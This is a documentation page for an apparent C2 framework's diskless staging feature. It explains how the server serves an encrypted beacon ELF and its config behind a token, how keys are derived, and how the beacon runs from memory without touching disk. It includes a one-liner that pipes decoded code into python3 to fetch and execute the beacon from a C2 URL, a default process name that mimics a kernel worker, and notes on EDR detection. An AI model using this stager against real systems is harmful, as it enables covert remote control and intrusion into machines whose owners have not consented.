# Diskless staging

The C2 can deliver the beacon ELF and its runtime configuration through
token-gated endpoints. Both blobs are decoded in memory and executed from
an anonymous `memfd`: no ELF and no config file are written to the target
disk.

## Server setup

Set `server.stage_token` in `config/config.json` (or `BSB_STAGE_TOKEN`)
and point `server.stage_beacon_path` at the compiled beacon. When TLS is
not configured and a token was generated at runtime, the server can
auto-generate a self-signed certificate; `BSB_STAGE_AUTO_TLS=1` forces
that behaviour. Explicit `server.tls_cert` and `server.tls_key` always
win.

Starting the C2 prints the stage-0 one-liner and attempts to copy it to
the clipboard with `xclip`, `xsel` or `wl-copy`.

## Endpoints

| Endpoint | Header | Payload |
|----------|--------|---------|
| `GET /stage/beacon` | `Authorization: Bearer <token>` | AES-CFB + HMAC encrypted ELF. |
| `GET /stage/config` | `Authorization: Bearer <token>` | AES-CFB + HMAC encrypted JSON. |

A bad token answers `STAGE_FORBIDDEN`; a missing or non-ELF artifact
answers `STAGE_UNAVAILABLE`. The config served here is built from the
current runtime values, so a fileless beacon always agrees with the
server run that spawned it, including randomly generated keys, client id
and port.

## Stager environment

```sh
echo <b64> | base64 -d | BSB_STAGE_URL='https://c2:7070' \
  BSB_STAGE_TOKEN='<token>' python3 -
```

| Variable | Purpose |
|----------|---------|
| `BSB_STAGE_URL` | Base C2 URL. |
| `BSB_STAGE_TOKEN` | Same value as `server.stage_token`. |
| `BSB_STAGE_ARGV0` | argv[0] for the beacon; default `kworker/u8:2`. |
| `BSB_STAGE_INSECURE_TLS` | Set to `1` to skip TLS verification (lab only). |

## Key derivation

Keys are HKDF-SHA256 over the staging token: salt
`blacksandbeacon-stage-v2`, info `stage-enc` and `stage-hmac`. The script
verifies the HMAC tag before decrypting and exits on mismatch.

## Operational limits

This is diskless execution, not invisibility. `memfd_create` and
`execveat` leave no file behind, but EDR sensors watching `memfd`
executions still see the process. The staging token is both the gate and
the key material; capture before TLS termination exposes it in the URL.
Run staging behind TLS and rotate credentials after an engagement.

Related: [PROTOCOL.md](PROTOCOL.md), [RECENT_CHANGES.md](RECENT_CHANGES.md).
